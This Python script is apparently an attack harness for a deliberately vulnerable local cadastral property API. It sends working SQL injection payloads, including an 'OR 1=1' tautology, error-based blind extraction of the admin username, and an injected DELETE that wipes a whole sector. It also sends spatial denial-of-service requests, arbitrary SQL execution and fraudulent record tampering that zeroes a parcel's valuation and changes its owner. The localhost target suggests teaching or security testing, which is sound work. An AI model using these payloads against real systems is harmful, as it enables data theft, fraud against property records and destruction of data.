import urllib.request
import urllib.error
import json

def test_attack(name, url, method='GET', data=None):
    req = urllib.request.Request(url, data=data, method=method)
    req.add_header('Content-Type', 'application/json')
    try:
        with urllib.request.urlopen(req) as resp:
            d = json.loads(resp.read().decode())
            predios = d.get('predios', [])
            total = d.get('total') or d.get('total_predios') or len(predios)
            has_geojson = sum(1 for p in predios if p.get('geojson') is not None)
            print(f"[OK 200] {name:22} -> predios: {len(predios):3d}, total: {total:3d}, con geojson: {has_geojson:3d}")
    except urllib.error.HTTPError as e:
        body = json.loads(e.read().decode()) if e.headers.get_content_type() == 'application/json' else e.reason
        print(f"[{e.code}] {name:22} -> {body}")
    except Exception as e:
        print(f"[FAIL]   {name:22} -> {e}")

print("--- RESETEANDO BD A 487 LOTES PARA PRUEBA LIMPIA ---")
req_reset = urllib.request.Request('http://localhost:8020/api/v1/admin/reset-catastro?scale=487', method='POST')
with urllib.request.urlopen(req_reset) as r:
    print("Reset:", r.read().decode())

print("\n--- ESCENARIOS DE ATAQUE (MODO VULNERABLE) ---")
test_attack('V1 Proximidad Radio', 'http://localhost:8020/api/v1/vulnerable/predios/radio?x=278957&y=8667542&distancia=50)%20OR%20(1=1&sector=0101&srid=32718')
test_attack('V2 GiST MBR BBox', 'http://localhost:8020/api/v1/vulnerable/predios/bbox?wkt_geom=LINESTRING(270000%208660000,%20290000%208680000)&sector=0101')
test_attack('V3 Error Based', 'http://localhost:8020/api/v1/vulnerable/predios/poligono?wkt_polygon=POLYGON((0%200,%200%201,%201%201,%201%200,%200%200))%27,%2032718))%20AND%20(1%20=%20(1%20/%20(CASE%20WHEN%20(SELECT%20SUBSTRING(username,%201,%201)%20FROM%20catastro_usuarios%20WHERE%20username=%27admin%27)%20=%20%27a%27%20THEN%200%20ELSE%201%20END)))%20AND%20ST_Intersects(objcad_lote_gemo,%20ST_GeomFromText(%27POLYGON((0%200,%200%201,%201%201,%201%200,%200%200))')
test_attack('V4 Spatial DoS', 'http://localhost:8020/api/v1/vulnerable/predios/analisis-expansion?buffer_metros=2500&quad_segs=192&cod_sector=0101')
test_attack('V5 Coercion Geom', 'http://localhost:8020/api/v1/vulnerable/ficha/geometria?id_lote=15010100000001&wkt_geom=GEOMETRYCOLLECTION(POINT(278957%208667542),%20LINESTRING(278957%208667542,%20279007%208667592))', method='POST')
test_attack('V6 SnapToGrid Colapso', 'http://localhost:8020/api/v1/vulnerable/predios/depurar-topologia?cod_sector=0101&tolerancia=5000.0&area_minima=1.0', method='POST')
test_attack('DML Tampering Fraude', 'http://localhost:8020/api/v1/vulnerable/ficha/modificar?id_lote=15010100000000&nuevo_autovaluo=0&nuevo_titular=HACKER_TERRENOS_ILEGAL', method='POST')
test_attack('Custom SQL', 'http://localhost:8020/api/v1/vulnerable/custom-sql', method='POST', data=b'{"query": "SELECT id_lote, cod_sector, area_grafica, tipo_suelo, ST_AsGeoJSON(ST_Transform(objcad_lote_gemo, 4326)) as geojson FROM tg_lote LIMIT 15;"}')
test_attack('DML Purga Total', 'http://localhost:8020/api/v1/vulnerable/predios/borrar?filtro_sector=0101%27%20OR%20%271%27=%271', method='DELETE')
